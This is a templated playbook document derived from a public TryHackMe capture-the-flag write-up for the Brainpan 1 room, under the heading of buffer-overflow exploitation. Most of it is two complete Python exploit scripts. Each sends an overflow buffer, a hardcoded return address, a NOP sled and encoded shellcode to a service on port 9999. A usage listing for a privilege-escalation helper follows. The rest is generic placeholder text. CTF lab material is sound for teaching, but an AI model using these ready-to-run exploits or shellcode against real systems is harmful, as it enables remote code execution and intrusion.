# Brainpan 1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6D246E925FCEE082`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/brainpan.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/brainpan.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Public tryhackme write-up for Brainpan 1.

## Concept

Public tryhackme write-up for Brainpan 1.

## Objective

Reproduce the documented solution for Brainpan 1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

nikto, netcat, python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
import socket

ip = "{target_ip}"
port = 9999

offset = 524
overflow = "A" * offset
retn = "\xf3\x12\x17\x31"
padding = "\x90" * 16

buf =  b""
buf += b"\xda\xd7\xd9\x74\x24\xf4\xb8\x3e\xf5\x45\x77\x5b\x29"
buf += b"\xc9\xb1\x31\x83\xeb\xfc\x31\x43\x14\x03\x43\x2a\x17"
buf += b"\xb0\x8b\xba\x55\x3b\x74\x3a\x3a\xb5\x91\x0b\x7a\xa1"
buf += b"\xd2\x3b\x4a\xa1\xb7\xb7\x21\xe7\x23\x4c\x47\x20\x43"
buf += b"\xe5\xe2\x16\x6a\xf6\x5f\x6a\xed\x74\xa2\xbf\xcd\x45"
buf += b"\x6d\xb2\x0c\x82\x90\x3f\x5c\x5b\xde\x92\x71\xe8\xaa"
buf += b"\x2e\xf9\xa2\x3b\x37\x1e\x72\x3d\x16\xb1\x09\x64\xb8"
buf += b"\x33\xde\x1c\xf1\x2b\x03\x18\x4b\xc7\xf7\xd6\x4a\x01"
buf += b"\xc6\x17\xe0\x6c\xe7\xe5\xf8\xa9\xcf\x15\x8f\xc3\x2c"
buf += b"\xab\x88\x17\x4f\x77\x1c\x8c\xf7\xfc\x86\x68\x06\xd0"
buf += b"\x51\xfa\x04\x9d\x16\xa4\x08\x20\xfa\xde\x34\xa9\xfd"
buf += b"\x30\xbd\xe9\xd9\x94\xe6\xaa\x40\x8c\x42\x1c\x7c\xce"
buf += b"\x2d\xc1\xd8\x84\xc3\x16\x51\xc7\x89\xe9\xe7\x7d\xff"
buf += b"\xea\xf7\x7d\xaf\x82\xc6\xf6\x20\xd4\xd6\xdc\x05\x2a"
buf += b"\x9d\x7d\x2f\xa3\x78\x14\x72\xae\x7a\xc2\xb0\xd7\xf8"
buf += b"\xe7\x48\x2c\xe0\x8d\x4d\x68\xa6\x7e\x3f\xe1\x43\x81"
buf += b"\xec\x02\x46\xe2\x73\x91\x0a\xcb\x16\x11\xa8\x13"

buffer = overflow + retn + padding + buf

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

try:
    s.connect((ip, port))
    print("Sending evil buffer...")
    s.send(buffer + "\r\n")
    print("Done!")
except:
    print("Could not connect.")
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
import socket

ip = "{target_ip}"
port = 9999

offset = 524
overflow = "A" * offset
retn = "\xf3\x12\x17\x31"
padding = "\x90" * 16

buf =  b""
buf += b"\xda\xd8\xba\xb4\xb7\xc5\xd1\xd9\x74\x24\xf4\x58\x31"
buf += b"\xc9\xb1\x12\x83\xe8\xfc\x31\x50\x13\x03\xe4\xa4\x27"
buf += b"\x24\x35\x10\x50\x24\x66\xe5\xcc\xc1\x8a\x60\x13\xa5"
buf += b"\xec\xbf\x54\x55\xa9\x8f\x6a\x97\xc9\xb9\xed\xde\xa1"
buf += b"\x33\x04\xe5\x7d\x2c\x1a\xe5\x6c\x7b\x93\x04\x3e\xe5"
buf += b"\xf4\x97\x6d\x59\xf7\x9e\x70\x50\x78\xf2\x1a\x05\x56"
buf += b"\x80\xb2\xb1\x87\x49\x20\x2b\x51\x76\xf6\xf8\xe8\x98"
buf += b"\x46\xf5\x27\xda"

buffer = overflow + retn + padding + buf

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

try:
    s.connect((ip, port))
    print("Sending evil buffer...")
    s.send(buffer + "\r\n")
    print("Done!")
except:
    print("Could not connect.")
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
Usage: /home/anansi/bin/anansi_util [action]
Where [action] is one of:
  - network
  - proclist
  - manual [command]

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/brainpan.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/brainpan.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
